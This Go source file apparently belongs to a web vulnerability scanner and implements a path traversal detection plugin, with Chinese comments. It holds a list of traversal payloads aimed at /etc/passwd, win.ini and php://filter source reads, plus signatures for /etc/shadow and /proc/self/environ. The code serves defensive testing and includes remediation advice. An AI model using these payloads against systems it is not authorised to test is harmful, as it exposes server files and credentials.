// path_traversal.go 实现路径穿越 (Path Traversal) 检测插件。
//
// 检测原理: 向疑似文件类参数(如 file/path/page/template 等)注入
// 相对路径与绝对路径穿越 payload (如 ../../../etc/passwd、
// ..\..\..\windows\win.ini、php://filter/...、file:///etc/passwd),
// 检查响应中是否包含目标文件的特征内容(root:x:0:0:、[fonts] 等)。
package plugins

import (
	"fmt"
	"net/http"
	"strings"

	"shadowless/backend/core/scanner"
	"shadowless/backend/types"
)

// PathTraversalPlugin 是路径穿越检测插件。
type PathTraversalPlugin struct{}

// pathFileSignatures 是穿越成功后响应中的文件内容特征。
var pathFileSignatures = []string{
	// /etc/passwd
	"root:x:0:0:",
	"root:!:0:0:",
	"daemon:x:1:1:",
	"bin:x:2:2:",
	"nobody:x:65534:",
	// /etc/hosts
	"127.0.0.1 localhost",
	"::1 localhost",
	// /etc/shadow (需要 root 权限)
	"root:$",
	// Windows win.ini
	"[fonts]",
	"[extensions]",
	"for 16-bit app support",
	// Windows system.ini
	"[386enh]",
	"[boot]",
	// /proc/version
	"Linux version",
	// /proc/self/environ
	"PATH=/usr",
	"USER=root",
	// php://filter base64 标记
	"PD9wa",   // "<?php" base64
	"PD9w",    // "<?p"
	"base64",
}

// pathParamCandidates 是疑似文件类参数名,大小写不敏感。
var pathParamCandidates = []string{
	"file", "path", "page", "template", "include", "require",
	"src", "source", "doc", "document", "download", "name",
	"image", "img", "resource", "res", "lang", "language",
	"location", "dir", "folder", "view", "target", "url",
	"load", "open", "read", "filename", "filepath", "realpath",
}

// pathMaxPayloads 限制单参数测试 payload 数量。
const pathMaxPayloads = 12

// init 注册路径穿越插件。
func init() {
	Register(&PathTraversalPlugin{})
}

// Name 返回插件唯一名称。
func (p *PathTraversalPlugin) Name() string { return "path-traversal" }

// Description 返回插件的可读描述。
func (p *PathTraversalPlugin) Description() string {
	return "向文件类参数注入 ../、..\\、file://、php:// 等穿越 payload,检查响应中是否包含被引用文件的内容。"
}

// Category 返回插件分类。
func (p *PathTraversalPlugin) Category() string { return "PathTraversal" }

// Severity 返回默认严重等级。
func (p *PathTraversalPlugin) Severity() types.Severity { return types.SeverityHigh }

// SupportedServices 返回支持的服务列表。
func (p *PathTraversalPlugin) SupportedServices() []string { return []string{"http", "https"} }

// Check 对当前目标执行路径穿越检测。
func (p *PathTraversalPlugin) Check(ctx *scanner.ScanContext) ([]types.Vulnerability, error) {
	if !supportsHTTP(ctx) {
		return nil, nil
	}
	params := queryParamValues(ctx.URL)
	if len(params) == 0 {
		return nil, nil
	}

	// 优先测试疑似文件类参数,若未识别则测试所有参数。
	targets := p.findFileParams(params)
	if len(targets) == 0 {
		for k := range params {
			targets = append(targets, k)
		}
	}
	if len(targets) > 5 {
		targets = targets[:5]
	}

	payloads := p.selectPayloads()
	logDebug(ctx, p.Name(), fmt.Sprintf("已加载 %d 条路径穿越 payload,将测试 %d 个参数", len(payloads), len(targets)))

	var vulns []types.Vulnerability
	seen := make(map[string]bool)
	headers := map[string]string{"Accept": "text/html,application/json;q=0.9"}

	for _, key := range targets {
		if ctx.IsCancelled() {
			break
		}
		vals := params[key]
		if len(vals) == 0 {
			vals = []string{""}
		}
		for _, val := range vals {
			found := false
			for _, payload := range payloads {
				if ctx.IsCancelled() {
					break
				}
				injected := withQueryParam(ctx.URL, key, val+payload)
				resp, body, err := sendRequest(ctx, http.MethodGet, injected, "", headers)
				if err != nil {
					logDebug(ctx, p.Name(), fmt.Sprintf("请求失败 %s=%s: %v", key, payload, err))
					continue
				}
				if !containsAnyFold(body, pathFileSignatures) {
					continue
				}
				sig := fmt.Sprintf("%s|%s", key, payload)
				if seen[sig] {
					continue
				}
				seen[sig] = true
				idx := indexOfAnyFold(body, pathFileSignatures)
				snippet := ""
				if idx >= 0 {
					start := idx - 40
					if start < 0 {
						start = 0
					}
					end := idx + 120
					if end > len(body) {
						end = len(body)
					}
					snippet = truncateString(body[start:end], 200)
				}
				evidence := fmt.Sprintf("参数 %q 注入 %q 后响应(状态码 %d)包含文件内容特征: %s",
					key, payload, resp.StatusCode, snippet)
				vulns = append(vulns, newVuln(ctx, p.Name(),
					"路径穿越 (参数: "+key+")",
					"目标参数在拼接文件路径时未过滤 ../ 等穿越字符,可被利用读取服务端任意文件(如 /etc/passwd、win.ini),泄露敏感配置与凭据。",
					evidence,
					"GET "+injected,
					truncateString(body, 500),
					"使用白名单校验文件名;严禁拼接用户输入到文件路径;使用 chroot 或最小权限运行服务进程;对路径进行 canonicalize 后校验是否在允许目录内。",
					types.SeverityHigh))
				found = true
				break
			}
			if found {
				break
			}
		}
	}
	return vulns, nil
}

// selectPayloads 从内嵌字典加载路径穿越 payload,失败时回退到内置集合。
func (p *PathTraversalPlugin) selectPayloads() []string {
	loaded := getGenerator().GetPayloads("PathTraversal")
	if len(loaded) == 0 {
		return pathFallbackPayloads()
	}
	if len(loaded) > pathMaxPayloads {
		return loaded[:pathMaxPayloads]
	}
	return loaded
}

// pathFallbackPayloads 在内嵌字典不可用时使用的回退 payload。
func pathFallbackPayloads() []string {
	return []string{
		"../../../etc/passwd",
		"../../../../etc/passwd",
		"../../../../../etc/passwd",
		"..%2f..%2f..%2fetc%2fpasswd",
		"....//....//....//etc/passwd",
		"../../../etc/hosts",
		"..\\..\\..\\windows\\win.ini",
		"..\\..\\..\\..\\windows\\win.ini",
		"..%5c..%5c..%5cwindows%5cwin.ini",
		"/etc/passwd",
		"file:///etc/passwd",
		"php://filter/convert.base64-encode/resource=index.php",
	}
}

// findFileParams 从查询参数中识别疑似文件类参数。
func (p *PathTraversalPlugin) findFileParams(params map[string][]string) []string {
	var out []string
	for k := range params {
		lower := strings.ToLower(k)
		for _, c := range pathParamCandidates {
			if lower == c || strings.Contains(lower, c) {
				out = append(out, k)
				break
			}
		}
	}
	return out
}
